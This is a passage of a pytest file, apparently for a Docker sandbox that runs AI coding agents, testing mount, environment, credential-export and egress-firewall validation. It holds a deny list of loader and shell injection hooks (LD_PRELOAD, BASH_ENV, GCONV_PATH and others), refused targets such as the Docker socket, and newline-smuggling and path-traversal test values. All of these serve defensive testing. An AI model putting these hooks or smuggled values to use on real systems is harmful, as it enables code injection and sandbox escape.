    _call_declared_creator(
        kind,
        declared_creator,
        ContainerOptions(docker_mode=mode, mounts=(invocation,)),
        env={"AGENT_PROMPT": "prompt"},
    )
    fragment = payloads[0]
    service = fragment["services"]["dev"]
    binds = [m for m in service["volumes"] if isinstance(m, dict) and m["type"] == "bind"]
    volumes = [m for m in service["volumes"] if isinstance(m, dict) and m["type"] == "volume"]
    assert binds == [
        {
            "type": "bind",
            "source": str(tmp_path / "archive$$disk"),
            "target": "/archive$$disk",
            "bind": {"create_host_path": False},
            **({"read_only": True} if read_only is True else {}),
        }
    ]
    assert volumes == [
        {"type": "volume", "source": "djinn-worker", "target": "/worker\n space$$cash"}
    ]
    assert fragment["volumes"] == {"djinn-worker": {"name": "djinn-worker"}}
    assert service["environment"]["CDP_HOST"] == "$$HOST $${HOST:-fallback}\n[brackets]"
    assert service["environment"]["EMPTY"] == ""
    assert service["environment"]["DJINN_DECLARED_VOLUME_TARGETS"] == json.dumps(
        ["/worker\n space$cash"]
    ).replace("$", "$$")
    assert declared_creator.environment["CDP_HOST"] == "$HOST ${HOST:-fallback}\n[brackets]"
    cmd, kwargs = commands[0]
    assert "CDP_HOST" not in kwargs["env"]
    if kind == "detached":
        assert service["working_dir"] == "/invocation"
        assert service["environment"]["AGENT_PROMPT"] == "prompt"
        assert kwargs["env"]["DJINN_DETACHED"] == "true"
    else:
        assert cmd[cmd.index("--workdir") + 1] == "/invocation"
        assert "AGENT_PROMPT=prompt" in cmd
        assert not any(arg.startswith("CDP_HOST=") for arg in cmd)
        assert cmd.index("run") > max(i for i, arg in enumerate(cmd) if arg == "-f")
    for cmd, _ in commands:
        overrides = generated_overrides(cmd)
        assert overrides
        assert all(not override.exists() for override in overrides)


@pytest.mark.parametrize("kind", ["interactive", "headless", "detached"])
@pytest.mark.parametrize(
    "cause",
    [
        "missing",
        "marker",
        "target",
        "volume",
        "environment",
        "schema",
        "caller",
        "socket",
        "mode-string",
        "mode-integer",
        "volume-ro",
        "volume-rw",
    ],
)
def test_declaration_refusal_precedes_creation(
    tmp_path, monkeypatch, declared_creator, kind, cause
):
    from djinn_in_a_box.core import docker
    from djinn_in_a_box.core.exceptions import DeclarationSpecificationError

    entry = {"source": str(tmp_path), "target": "/archive"}
    env, caller = {}, {}
    if cause == "missing":
        entry["source"] = str(tmp_path / "missing")
    elif cause == "marker":
        entry["marker"] = ".missing"
    elif cause in ("target", "socket"):
        entry["target"] = "/home/dev/.codex" if cause == "target" else "/var/run/docker.sock"
    elif cause in ("mode-string", "mode-integer"):
        entry["read_only"] = "true" if cause == "mode-string" else 1
    elif cause in ("volume-ro", "volume-rw"):
        entry = {
            "volume": True,
            "target": "/extra",
            "backup": "none",
            "read_only": cause == "volume-ro",
        }
    elif cause == "schema":
        entry["backup"] = "data"
    elif cause == "volume":
        entry = {"volume": True, "target": "/extra", "backup": "none"}
    elif cause == "environment":
        env = {"DOCKER_HOST": "do not echo"}
    else:
        env = {"CDP_HOST": "do not echo"}
        caller = {"CDP_HOST": "caller"}
    name = "uv-cache" if cause == "volume" else "archive"
    config = declared_creator.model_copy(update={"mounts": {name: entry}, "environment": env})
    run = MagicMock()
    allocation = MagicMock()
    monkeypatch.setattr(docker.subprocess, "run", run)
    monkeypatch.setattr(docker.tempfile, "mkstemp", allocation)
    with pytest.raises(DeclarationSpecificationError) as exc:
        _call_declared_creator(kind, config, env=caller)
    text = str(exc.value)
    assert (
        "DOCKER_HOST" if cause == "environment" else "CDP_HOST" if cause == "caller" else name
    ) in text
    assert {
        "missing": "does not exist",
        "marker": "marker",
        "target": "conflict",
        "socket": "conflict",
        "volume": "built-in volume",
        "environment": "reserved",
        "schema": "backup",
        "mode-string": "invalid read_only: value must be a boolean",
        "mode-integer": "invalid read_only: value must be a boolean",
        "volume-ro": "invalid read_only: field is not supported for this mount kind",
        "volume-rw": "invalid read_only: field is not supported for this mount kind",
        "caller": "caller",
    }[cause] in text
    assert "do not echo" not in text
    run.assert_not_called()
    allocation.assert_not_called()
    assert not (tmp_path / "missing").exists() and not (tmp_path / ".missing").exists()


@pytest.mark.parametrize("kind", ["interactive", "headless", "detached"])
@pytest.mark.parametrize("outcome", ["success", "exception", "timeout"])
def test_declaration_override_cleanup(
    monkeypatch, declared_creator, generated_overrides, kind, outcome
):
    from djinn_in_a_box.core import docker

    paths = []

    def run(cmd, **kwargs):
        paths.extend(generated_overrides(cmd))
        assert paths and paths[-1].exists()
        if outcome == "exception":
            raise RuntimeError("Docker failed")
        if outcome == "timeout":
            raise subprocess.TimeoutExpired(cmd, 1)
        return MagicMock(returncode=0, stdout="", stderr="")

    monkeypatch.setattr(docker.subprocess, "run", run)
    if outcome == "exception":
        with pytest.raises((RuntimeError, subprocess.TimeoutExpired)):
            _call_declared_creator(
                kind, declared_creator, **({"timeout": 1} if kind != "detached" else {})
            )
    else:
        _call_declared_creator(
            kind, declared_creator, **({"timeout": 1} if kind != "detached" else {})
        )
    assert paths and all(not path.exists() for path in paths)


def test_generated_overrides_ignore_other_djinn_paths(tmp_path, generated_overrides):
    temp = Path(tempfile.gettempdir())
    cmd = [
        "-p",
        "djinn-in-a-box",
        "-f",
        str(tmp_path / "djinn-detach-export" / "docker-compose.yml"),
        "-f",
        str(tmp_path / "djinn-run-stray.yml"),
        "-f",
        str(temp / "compose-extra.yml"),
        "-f",
        str(temp / "djinn-run-generated.txt"),
        "--env-file",
        str(temp / "djinn-run-flagged.yml"),
        "-f",
        str(temp / "djinn-run-generated.yml"),
        "-f",
        str(temp / "djinn-detach-generated.yml"),
        "run",
    ]

    assert generated_overrides(cmd) == [
        temp / "djinn-run-generated.yml",
        temp / "djinn-detach-generated.yml",
    ]
    assert generated_overrides(cmd, "djinn-detach-") == [temp / "djinn-detach-generated.yml"]


@pytest.mark.parametrize("prefix", ["djinn-detach-", "djinn-run-", "djinn-probe-"])
def test_generated_overrides_match_real_creation(
    tmp_path, monkeypatch, generated_overrides, prefix
):
    monkeypatch.chdir(tmp_path)
    (tmp_path / "temp").mkdir()
    # mkstemp normalizes its relative cached temp directory to an absolute parent.
    monkeypatch.setattr(tempfile, "tempdir", "temp")

    with docker_mod._compose_override({}, prefix=prefix) as path:
        assert generated_overrides(["-f", str(path)]) == [path]
        assert generated_overrides(["-f", str(path)], prefix) == [path]


def test_compose_reservations_match(tmp_path, monkeypatch, compose_yaml_loader):
    import socket

    import yaml

    from djinn_in_a_box.config.declarations import COMPOSE_ENV_KEYS, RESERVED_ENVIRONMENT
    from djinn_in_a_box.config.defaults import VOLUME_CATEGORIES
    from djinn_in_a_box.core import desktop, docker, session

    root = Path(__file__).resolve().parents[1]
    keys, names = set(), set()
    for path in root.glob("docker-compose*.yml"):
        data = yaml.load(path.read_text(), Loader=compose_yaml_loader)
        if path.name == "docker-compose.run.yml":
            assert set(data) == {"services"}
            assert data["services"] == {"dev": {"networks": ["default"]}}
        for service in data["services"].values():
            environment = service.get("environment", {})
            keys.update(
                environment
                if isinstance(environment, dict)
                else (item.split("=", 1)[0] for item in environment)
            )
        names.update(volume["name"] for volume in data.get("volumes", {}).values())
    assert keys == COMPOSE_ENV_KEYS
    assert names == {v for values in VOLUME_CATEGORIES.values() for v in values}
    assert set(docker.build_compose_env(None)) <= RESERVED_ENVIRONMENT.keys()
    pulse = tmp_path / "pulse" / "native"
    pulse.parent.mkdir()
    pulse.touch()
    key = tmp_path / "age-key"
    key.touch()
    key.chmod(0o600)
    config = AppConfig(code_dir=tmp_path, sops_age_key_file=key)
    assert set(docker.build_compose_env(config)) <= RESERVED_ENVIRONMENT.keys()
    monkeypatch.setenv("XDG_RUNTIME_DIR", str(tmp_path))
    with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as bus:
        bus.bind(str(tmp_path / "bus"))
        runtime_args = [
            *docker.get_sops_age_key_mount_args(config),
        ]
    emitted = docker._env_pairs_from_mount_args(runtime_args)
    assert emitted.keys() == {"SOPS_AGE_KEY_FILE"}
    assert emitted.keys() <= RESERVED_ENVIRONMENT.keys()
    assert set(session._SESSION_ENV) <= RESERVED_ENVIRONMENT.keys()
    for channel in ("dbus", "audio"):
        endpoint = desktop.DesktopEndpoint(channel, tmp_path / channel, True)
        fragment = desktop.helper_fragment(endpoint, "sha256:local", "generation", "generation")
        fragment["services"]["dev"] = {"environment": dict.fromkeys(desktop.MANAGED_ENV)}
        desktop.add_delivery(fragment, endpoint)
        delivery = fragment["services"]["dev"]
        assert set(delivery["environment"]) <= RESERVED_ENVIRONMENT.keys()
        assert endpoint.volume in VOLUME_CATEGORIES["none"]
        assert delivery["volumes"] == [
            {
                "type": "volume",
                "source": f"desktop-{channel}",
                "target": endpoint.target,
                "read_only": True,
            }
        ]
        assert {
            key: delivery["environment"][key] for key in endpoint.environment
        } == endpoint.environment
    assert {
        "AGENT_PROMPT",
        "PULSE_SERVER",
        "DBUS_SESSION_BUS_ADDRESS",
        "SOPS_AGE_KEY_FILE",
        "DJINN_DECLARED_VOLUME_TARGETS",
    } <= RESERVED_ENVIRONMENT.keys()


def _check_startup_environment_classes(root: Path) -> None:
    from djinn_in_a_box.config.declarations import RESERVED_ENVIRONMENT

    paths = [
        root / "Dockerfile",
        *(root / "scripts").rglob("*"),
        *(root / "tools").rglob("*"),
        *(root / "helpers").rglob("*"),
    ]
    pattern = (
        r"(?<![A-Za-z0-9_])([A-Z_][A-Z0-9_]*)\s*=(?!=)|\bexport\s+([A-Z_][A-Z0-9_]*)|"
        r"\$\{([A-Z_][A-Z0-9_]*):-|^(?:ENV|ARG)\s+([A-Z_][A-Z0-9_]*)"
    )
    # These names are local script/Python constants, never caller environment.
    exceptions = {
        # The wrapper sets dev identity post-drop, overrides config and never reads it.
        "USER",
        "LOGNAME",
        "_OUTPUT_LIB_DEFAULT",
        "_MCP_REGISTER_DIR",
        "_OUTPUT_LIB",
        "_DJINN_STATE_PERSISTED",
        "_DJINN_OUTPUT_LIB_LOADED",
        "ALL",  # sudoers ALL=(ALL) grammar, not an environment assignment.
        "POLICY",
        "DROP",
        "FLOOR",  # Image-owned Python constants, never environment.
        "DIRECTORY_FLAGS",  # codex-daemon-policy.py constants, never environment.
        "TERMINATE_GRACE",
        "UPDATE_TIMEOUT",
        "VERSION_TIMEOUT",
    }
    classified = RESERVED_ENVIRONMENT.keys() | exceptions
    findings = []
    for path in sorted(paths):
        if not path.is_file() or "__pycache__" in path.parts:
            continue
        # Blank comment lines preserve source positions. Heredoc content stays in the scan.
        text = "\n".join(
            "" if line.lstrip().startswith("#") else line for line in path.read_text().split("\n")
        )
        for match in re.finditer(pattern, text, re.M):
            name = match[match.lastindex]
            if name not in classified:
                line = text.count("\n", 0, match.start(match.lastindex)) + 1
                findings.append(f"{path.relative_to(root)}:{line}: {name}")
    if findings:
        pytest.fail(
            "Unclassified startup environment names. Add environment names to "
            "DJINN_ENV_KEYS or rename non-environment constants.\n" + "\n".join(findings),
            pytrace=False,
        )


def test_startup_environment_class_guard() -> None:
    _check_startup_environment_classes(Path(__file__).resolve().parents[1])


def test_startup_environment_class_guard_reports_each_location(tmp_path: Path) -> None:
    (tmp_path / "Dockerfile").write_text("ENV NEW_SETTING value\n")
    scripts = tmp_path / "scripts"
    scripts.mkdir()
    (scripts / "example.py").write_text(
        "# IGNORE_ME = 1\nHOME = ''\nFLOOR = 0\nFILENAME == ARGV[1]\nNEW_SETTING = 2\n"
        "# A form feed does not start a new source line.\n\fNEW_PYTHON = 1\n"
    )

    with pytest.raises(pytest.fail.Exception) as failure:
        _check_startup_environment_classes(tmp_path)

    message, *locations = str(failure.value).splitlines()
    assert "DJINN_ENV_KEYS" in message
    assert "rename non-environment constants" in message
    assert locations[:2] == ["Dockerfile:1: NEW_SETTING", "scripts/example.py:5: NEW_SETTING"]
    assert locations[2:] == ["scripts/example.py:7: NEW_PYTHON"]


def test_captured_runs_never_read_the_terminal(monkeypatch):
    # A Compose prompt must not wait on the caller's terminal until the timeout.
    seen = {}

    def run(cmd, **kwargs):
        seen.update(kwargs)
        return subprocess.CompletedProcess(cmd, 0, "", "")

    monkeypatch.setattr(docker_mod.subprocess, "run", run)
    assert docker_mod._run_captured(["docker", "version"]).success
    assert seen["stdin"] is subprocess.DEVNULL


@pytest.mark.parametrize("name", ["..", "a/b", "unknown", "/absolute", ""])
def test_restore_sync_path_rejects_unknown_names_before_filesystem_access(
    tmp_path: Path,
    name: str,
) -> None:
    root = tmp_path / "parent/config"
    root.mkdir(parents=True)
    sibling = root.parent / "keep"
    sibling.write_bytes(b"must survive")
    staging = tmp_path / "staging"
    archive = staging / f"djinn-sync-{name}.tar.gz"
    archive.parent.mkdir(parents=True, exist_ok=True)
    archive.touch()
    with (
        patch.object(Path, "exists", side_effect=AssertionError("filesystem before allowlist")),
        patch.object(docker_mod, "get_config_root") as get_root,
        patch.object(docker_mod, "clear_directory") as clear,
        patch.object(docker_mod, "_run_captured") as extract,
    ):
        result = restore_sync_path(name, staging)
    assert result.returncode == 1
    assert result.stderr == f"Unknown sync path name: {name}"
    assert not result.extraction_admitted
    get_root.assert_not_called()
    clear.assert_not_called()
    extract.assert_not_called()
    assert root.is_dir()
    assert sibling.read_bytes() == b"must survive"


@pytest.mark.parametrize("name", [n for names in docker_mod.SYNC_PATHS.values() for n in names])
def test_restore_sync_path_admits_every_configured_name(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    name: str,
) -> None:
    root = tmp_path / "config"
    staging = tmp_path / "staging"
    staging.mkdir()
    (staging / f"djinn-sync-{name}.tar.gz").touch()
    monkeypatch.setenv("DJINN_CONFIG_ROOT", str(root))
    with patch.object(docker_mod, "_run_captured", return_value=docker_mod.RunResult(0)) as extract:
        result = restore_sync_path(name, staging)
    assert result.success
    assert result.extraction_admitted
    assert (root / name).is_dir()
    extract.assert_called_once_with(
        ["tar", "xzf", str(staging / f"djinn-sync-{name}.tar.gz"), "-C", str(root / name)],
        pass_fds=(),
    )


def test_restore_sync_path_hands_inherited_descriptors_to_the_extraction(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    staging = tmp_path / "staging"
    staging.mkdir()
    (staging / "djinn-sync-opencode.tar.gz").touch()
    monkeypatch.setenv("DJINN_CONFIG_ROOT", str(tmp_path / "config"))
    with patch.object(docker_mod, "_run_captured", return_value=docker_mod.RunResult(0)) as extract:
        assert restore_sync_path("opencode", staging, inherit_fds=(7,)).success
    assert extract.call_args.kwargs == {"pass_fds": (7,)}


def test_run_captured_keeps_only_passed_descriptors_open_in_the_child(tmp_path: Path) -> None:
    descriptor = os.open(tmp_path, os.O_RDONLY | os.O_DIRECTORY)
    probe = [sys.executable, "-c", "import os, sys; os.fstat(int(sys.argv[1]))", str(descriptor)]
    try:
        assert docker_mod._run_captured(probe, pass_fds=(descriptor,)).success
        assert not docker_mod._run_captured(probe).success
    finally:
        os.close(descriptor)


def test_security_model_states_audit_agent_trust_boundary() -> None:
    text = (Path(__file__).parents[1] / "SECURITY-MODEL.md").read_text()
    assert (
        "The audit agent is trusted at the level of the Docker socket and the read-write "
        "`~/.djinn` mount; the audit-session design protects Djinn's own flows, "
        "not against the agent."
    ) in " ".join(text.split())


def test_security_model_names_guarded_backup_restore_pathname_exception() -> None:
    text = (Path(__file__).parents[1] / "SECURITY-MODEL.md").read_text()
    section = text.split("## Host-side workflow publishing\n", 1)[1].split("\n## ", 1)[0]
    paragraph = " ".join(section.split())
    assert (
        "Backup and restore keep pathname tar and the post-restore chmod walk "
        "under the lifecycle guard with no Djinn container running"
    ) in paragraph


def test_running_discovery_has_prefix_deadline_and_closed_stdin(monkeypatch):
    calls = []

    def timed_out(argv, **kwargs):
        calls.append((argv, kwargs))
        assert argv[-1] == "name=djinn-discard-test"
        assert kwargs["stdin"] == subprocess.DEVNULL
        assert kwargs["timeout"] == 0.25
        raise subprocess.TimeoutExpired(argv, kwargs["timeout"])

    monkeypatch.setattr(docker_mod.subprocess, "run", timed_out)
    assert docker_mod.get_running_containers("djinn-discard-test", timeout=0.25) is None
    assert len(calls) == 1


@pytest.mark.parametrize("through_sync", [False, True])
@pytest.mark.parametrize("denied_errno", [errno.EACCES, errno.EBUSY, errno.EPERM])
def test_clear_keeps_named_top_level_entries_and_mount_placeholders(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    through_sync: bool,
    denied_errno: int,
) -> None:
    root = tmp_path / "carrier"
    root.mkdir()
    kept = root / "credentials.removed.json"
    kept.write_text("[]")
    placeholder = root / "mount"
    placeholder.mkdir()
    _deny_empty_placeholder_removal(monkeypatch, placeholder, denied_errno)
    (root / "nested").mkdir()
    (root / "nested" / kept.name).touch()
    (root / "discard").touch()
    keep = frozenset({kept.name})
    if through_sync:
        assert clear_sync_path(root, keep=keep)
    else:
        contained_paths.clear_directory(root, keep=keep)
    assert kept.read_text() == "[]"
    assert {child.name for child in root.iterdir()} == {kept.name, "mount"}
    assert not list(placeholder.iterdir())


@pytest.mark.parametrize("kind", ["volume", "bind"])
def test_credential_export_never_pulls_an_image(kind) -> None:
    argv = docker_mod._export_argv("djinn-in-a-box:latest", "dummy-data", kind, "dummy-token")
    assert argv[argv.index("--pull") + 1] == "never"
    assert "--read-only" not in argv


@pytest.mark.parametrize("exists", [False, True])
def test_export_existing_opencode_data_reuses_adapter(exists: bool) -> None:
    with (
        patch.object(
            docker_mod,
            "_run_captured",
            return_value=docker_mod.RunResult(
                0, stdout="djinn-opencode-data\n" if exists else "djinn-other\n"
            ),
        ) as probe,
        patch.object(docker_mod, "export_opencode_credentials", return_value=b"[]") as export,
    ):
        assert docker_mod.export_opencode_data_credentials() == b"[]"
    probe.assert_called_once_with(
        [docker_mod.DOCKER_EXECUTABLE, "volume", "ls", "--format", "{{.Name}}"], timeout=5
    )
    if exists:
        export.assert_called_once_with(
            image="djinn-in-a-box:latest", source="djinn-opencode-data", kind="volume"
        )
    else:
        export.assert_not_called()


def test_opencode_export_refuses_an_unverified_volume_lookup() -> None:
    sentinel = os.urandom(32).hex()
    result = docker_mod.RunResult(1, stdout=sentinel, stderr=sentinel)
    assert sentinel in result.stdout and sentinel in result.stderr
    with (
        patch.object(docker_mod, "_run_captured", return_value=result),
        patch.object(docker_mod, "export_opencode_credentials") as export,
        pytest.raises(
            docker_mod.CredentialExportError, match="existence could not be verified"
        ) as exc,
    ):
        docker_mod.export_opencode_data_credentials()
    assert sentinel not in str(exc.value)
    export.assert_not_called()


_EGRESS_PREPARE_COMPANIONS = docker_mod._prepare_companions


@pytest.fixture
def egress_compose(monkeypatch, mock_app_config):
    from djinn_in_a_box.core.egress import plan_egress

    monkeypatch.setattr(docker_mod.host_sealing, "execution_paths", lambda: {})

    monkeypatch.setattr(docker_mod, "get_shell_mount_args", _empty_mount_args)
    monkeypatch.setattr(docker_mod, "get_sops_age_key_mount_args", _empty_mount_args)
    monkeypatch.setattr(docker_mod, "_prepare_companions", _EGRESS_PREPARE_COMPANIONS)
    discover = MagicMock(return_value=[])
    monkeypatch.setattr(docker_mod.desktop, "discover_desktop_endpoints", discover)
    helper = MagicMock(side_effect=AssertionError("desktop helper called"))
    monkeypatch.setattr(docker_mod.desktop, "helper_fragment", helper)
    monkeypatch.setattr(docker_mod.desktop, "add_delivery", helper)
    observed = []

    def run(argv, **kwargs):
        override = Path(argv[argv.index("run") - 1])
        assert argv[argv.index("run") - 2] == "-f"
        observed.append((argv, json.loads(override.read_text())))
        return subprocess.CompletedProcess(argv, 0, "agent stdout", "djinn-egress: locked 2\n")

    monkeypatch.setattr(docker_mod.subprocess, "run", run)
    plan = plan_egress(["API.Example:443"], resolve=lambda _: ["8.8.8.8", "1.1.1.1"])
    return mock_app_config, plan, observed, discover, helper


def test_egress_real_override_and_default_compose_contract(egress_compose):
    config, plan, observed, discover, helper = egress_compose
    result = compose_run(
        config,
        ContainerOptions(egress=plan, firewall_enabled=True),
        command="agent",
        interactive=False,
    )
    argv, fragment = observed[-1]
    dev = fragment["services"]["dev"]
    assert dev["user"] == "0:0"
    assert dev["entrypoint"] == ["/usr/local/bin/djinn-egress-init"]
    assert dev["extra_hosts"] == ["api.example:1.1.1.1", "api.example:8.8.8.8"]
    assert dev["environment"]["DJINN_EGRESS_ALLOW"] == "1.1.1.1/32:443 8.8.8.8/32:443"
    assert "ENABLE_FIREWALL=true" in argv
    assert not any(arg.startswith("DJINN_EGRESS_ALLOW=") for arg in argv)
    assert not any(name.startswith("desktop-") for name in fragment.get("volumes", {}))
    assert not any(name.startswith("desktop-") for name in fragment["services"])
    assert all(dev["environment"][name] is None for name in docker_mod.desktop.MANAGED_ENV)
    discover.assert_not_called()
    helper.assert_not_called()
    assert result.stdout == "agent stdout"
    assert result.stderr == "djinn-egress: locked 2\n"

    base = yaml.safe_load((Path(__file__).parents[1] / "docker-compose.yml").read_text())
    assert base["services"]["dev"]["extra_hosts"] == ["host.docker.internal:host-gateway"]
    # Compose unions extra_hosts sequences; pins cannot replace the built-in alias.
    assert set(base["services"]["dev"]["extra_hosts"] + dev["extra_hosts"]) == {
        "host.docker.internal:host-gateway",
        "api.example:1.1.1.1",
        "api.example:8.8.8.8",
    }

    compose_run(config, ContainerOptions(), interactive=False)
    _, default = observed[-1]
    assert not {"user", "entrypoint", "extra_hosts"}.intersection(default["services"]["dev"])
    assert "DJINN_EGRESS_ALLOW" not in default["services"]["dev"]["environment"]
    assert "ENABLE_FIREWALL=false" in observed[-1][0]
    discover.assert_not_called()
    helper.assert_not_called()
    assert not any(name.startswith("desktop-") for name in default.get("volumes", {}))
    assert not any(name.startswith("desktop-") for name in default["services"])
    assert all(
        default["services"]["dev"]["environment"][name] is None
        for name in docker_mod.desktop.MANAGED_ENV
    )


@pytest.mark.parametrize(
    ("service", "mode"),
    [("other", DockerMode.NONE), ("dev", DockerMode.AGENT), ("dev", DockerMode.DIRECT)],
)
def test_egress_unsupported_compose_modes_before_runtime(
    egress_compose,
    monkeypatch,
    service,
    mode,
):
    config, plan, observed, _, _ = egress_compose
    monkeypatch.setattr(docker_mod, "git_runtime", MagicMock(side_effect=AssertionError("runtime")))
    with pytest.raises(ValueError, match="dev service without Docker"):
        compose_run(
            config,
            ContainerOptions(egress=plan, docker_mode=mode),
            service=service,
            interactive=False,
        )
    assert observed == []


def test_egress_detached_refused_without_subprocess(egress_compose):
    config, plan, observed, _, _ = egress_compose
    with pytest.raises(ValueError, match="only supported by compose_run"):
        compose_up_detached(config, ContainerOptions(egress=plan))
    assert observed == []


_EGRESS_HOOKS = [
    "ZDOTDIR",
    "LD_PRELOAD",
    "LD_AUDIT",
    "LD_LIBRARY_PATH",
    "LD_CUSTOM",
    "GLIBC_TUNABLES",
    "GCONV_PATH",
    "LOCPATH",
    "NLSPATH",
    "BASH_ENV",
    "ENV",
    "BASHOPTS",
    "SHELLOPTS",
    "BASH_FUNC_poison%%",
]


@pytest.mark.parametrize("key", _EGRESS_HOOKS)
@pytest.mark.parametrize("source", ["config", "caller"])
def test_egress_hook_refusals_before_runtime(egress_compose, monkeypatch, key, source):
    from djinn_in_a_box.core.exceptions import EgressSpecificationError

    config, plan, observed, _, _ = egress_compose
    runtime = MagicMock(side_effect=AssertionError("allocated generation"))
    monkeypatch.setattr(docker_mod, "git_runtime", runtime)
    env = {key: ""} if source == "caller" else None
    if source == "config":
        config = config.model_copy(update={"environment": {key: ""}})
    with pytest.raises((EgressSpecificationError, MountSpecificationError), match=key):
        compose_run(config, ContainerOptions(egress=plan), env=env, interactive=False)
    runtime.assert_not_called()
    assert observed == []


@pytest.mark.parametrize(
    "target",
    [
        "/",
        "/bin",
        "/sbin",
        "/usr",
        "/usr/local/bin",
        "/etc",
        "/lib",
        "/lib64",
        "/run",
        "/var/run",
        "/run/xtables.lock",
        "/home",
        "/home/dev",
        "/home/../usr",
    ],
)
@pytest.mark.parametrize("source", ["runtime", "declared"])
def test_egress_mount_refusals_before_runtime(
    egress_compose,
    monkeypatch,
    tmp_path,
    target,
    source,
):
    from djinn_in_a_box.core.exceptions import EgressSpecificationError

    config, plan, observed, _, _ = egress_compose
    runtime = MagicMock(side_effect=AssertionError("allocated generation"))
    monkeypatch.setattr(docker_mod, "git_runtime", runtime)
    mounts = ()
    if source == "runtime":
        mounts = (ContainerMount(tmp_path, Path(target), True),)
    else:
        config = config.model_copy(
            update={
                "mounts": {
                    "input": {"source": str(tmp_path), "target": target, "read_only": True},
                }
            }
        )
    with pytest.raises(
        (EgressSpecificationError, MountSpecificationError, MountCollisionError),
        match="target|conflicts",
    ):
        compose_run(config, ContainerOptions(egress=plan, mounts=mounts), interactive=False)
    runtime.assert_not_called()
    assert observed == []


@pytest.mark.parametrize("target", ["/home/dev/workspace", "/home/dev/input", "/opt/data"])
@pytest.mark.parametrize("source", ["runtime", "declared"])
def test_egress_safe_mounts(egress_compose, tmp_path, target, source):
    config, plan, observed, _, _ = egress_compose
    mounts = ()
    if source == "runtime":
        mounts = (ContainerMount(tmp_path, Path(target), True),)
    else:
        config = config.model_copy(
            update={
                "mounts": {
                    "input": {"source": str(tmp_path), "target": target, "read_only": True},
                }
            }
        )
    assert (
        compose_run(
            config, ContainerOptions(egress=plan, mounts=mounts), interactive=False
        ).returncode
        == 0
    )
    argv, fragment = observed[-1]
    if source == "runtime":
        assert f"{tmp_path}:{target}:ro" in argv
    else:
        assert fragment["services"]["dev"]["volumes"][0]["target"] == target


@pytest.mark.parametrize("key", _EGRESS_HOOKS)
def test_hook_caller_environment_unchanged_without_egress(egress_compose, key):
    config, _, observed, _, _ = egress_compose
    assert (
        compose_run(config, ContainerOptions(), env={key: "value"}, interactive=False).returncode
        == 0
    )
    assert f"{key}=value" in observed[-1][0]


@pytest.mark.parametrize("key", _EGRESS_HOOKS)
@pytest.mark.parametrize("source", ["config", "caller"])
def test_egress_hook_class_guard(tmp_path, key, source):
    from djinn_in_a_box.core.exceptions import EgressSpecificationError

    config = AppConfig(code_dir=tmp_path).model_copy(
        update={"environment": {key: ""} if source == "config" else {}}
    )
    with pytest.raises(EgressSpecificationError, match=key):
        docker_mod.validate_egress_inputs(
            config,
            (),
            {key: ""} if source == "caller" else {},
        )


@pytest.mark.parametrize(
    "target",
    [
        "/",
        "/bin",
        "/sbin",
        "/usr",
        "/etc",
        "/lib",
        "/lib64",
        "/run",
        "/var/run",
        "/home",
        "/home/dev",
        "/bin/tool",
        "/sbin/tool",
        "/usr/local/bin",
        "/etc/config",
        "/lib/module",
        "/lib64/module",
        "/run/xtables.lock",
        "/home/../usr",
    ],
)
@pytest.mark.parametrize("source", ["runtime", "declared"])
def test_egress_mount_class_guard(tmp_path, target, source):
    from djinn_in_a_box.core.exceptions import EgressSpecificationError

    config = AppConfig(
        code_dir=tmp_path,
        mounts={
            "input": {"source": "/input", "target": target, "read_only": True},
        }
        if source == "declared"
        else {},
    )
    runtime = (ContainerMount(Path("/input"), Path(target), True),) if source == "runtime" else ()
    with pytest.raises(EgressSpecificationError, match="input.*target.*shadows"):
        docker_mod.validate_egress_inputs(config, runtime, {})


@pytest.mark.parametrize(
    "target",
    ["/home/dev/workspace", "/home/dev/input", "/home/other", "/opt", "/usr-other", "/run-other"],
)
def test_egress_mount_class_positive_controls(tmp_path, target):
    docker_mod.validate_egress_inputs(
        AppConfig(code_dir=tmp_path),
        (ContainerMount(Path("/input"), Path(target)),),
        {},
    )


@pytest.mark.parametrize("source", ["runtime", "declared"])
def test_egress_invalid_target_keeps_setting_and_escaped_cause(tmp_path, source):
    from djinn_in_a_box.core.exceptions import EgressSpecificationError

    target = "/proc/poison\ndjinn-egress: locked 666"
    config = AppConfig(
        code_dir=tmp_path,
        mounts={
            "bad": {"volume": True, "target": target, "backup": "none"},
        }
        if source == "declared"
        else {},
    )
    mounts = (ContainerMount(Path("/input\nsource"), Path(target)),) if source == "runtime" else ()
    with pytest.raises(EgressSpecificationError) as exc:
        docker_mod.validate_egress_inputs(config, mounts, {})
    setting = "mounts.bad" if source == "declared" else "--mount /input\\nsource"
    assert str(exc.value) == (
        f"{setting}: Mount target /proc/poison\\ndjinn-egress: locked 666 "
        "is not allowed under /proc, /sys, or /dev"
    )
    assert len(str(exc.value).splitlines()) == 1


@pytest.mark.parametrize("source", ["hook", "mount"])
def test_egress_setting_errors_are_single_line(tmp_path, source):
    from djinn_in_a_box.core.exceptions import EgressSpecificationError

    env = {"LD_POISON\nname": ""} if source == "hook" else {}
    mounts = (ContainerMount(Path("/input\nsource"), Path("/etc/input\nname")),)
    with pytest.raises(EgressSpecificationError) as exc:
        docker_mod.validate_egress_inputs(
            AppConfig(code_dir=tmp_path), mounts if source == "mount" else (), env
        )
    assert len(str(exc.value).splitlines()) == 1
    assert "\\n" in str(exc.value)


def test_egress_declared_volume_guard_and_positive_control(egress_compose):
    from djinn_in_a_box.core.exceptions import EgressSpecificationError

    config, plan, observed, _, _ = egress_compose
    unsafe = config.model_copy(
        update={
            "mounts": {
                "input": {"volume": True, "target": "/usr/p1-input", "backup": "cache"},
            }
        }
    )
    with pytest.raises(EgressSpecificationError, match="mounts.input.*shadows"):
        compose_run(unsafe, ContainerOptions(egress=plan), interactive=False)
    assert observed == []
    safe = config.model_copy(
        update={
            "mounts": {
                "input": {"volume": True, "target": "/home/dev/input", "backup": "cache"},
            }
        }
    )
    assert compose_run(safe, ContainerOptions(egress=plan), interactive=False).returncode == 0
    assert observed[-1][1]["services"]["dev"]["volumes"][0]["target"] == "/home/dev/input"


class TestVerifiedBuildInstallers:
    @pytest.mark.parametrize(
        "tool,pin,target,arch",
        [
            ("ohmyzsh", "OH_MY_ZSH_SHA256", ".oh-my-zsh/oh-my-zsh.sh", None),
            ("posh-linux-amd64", "OH_MY_POSH_SHA256", ".local/bin/oh-my-posh", None),
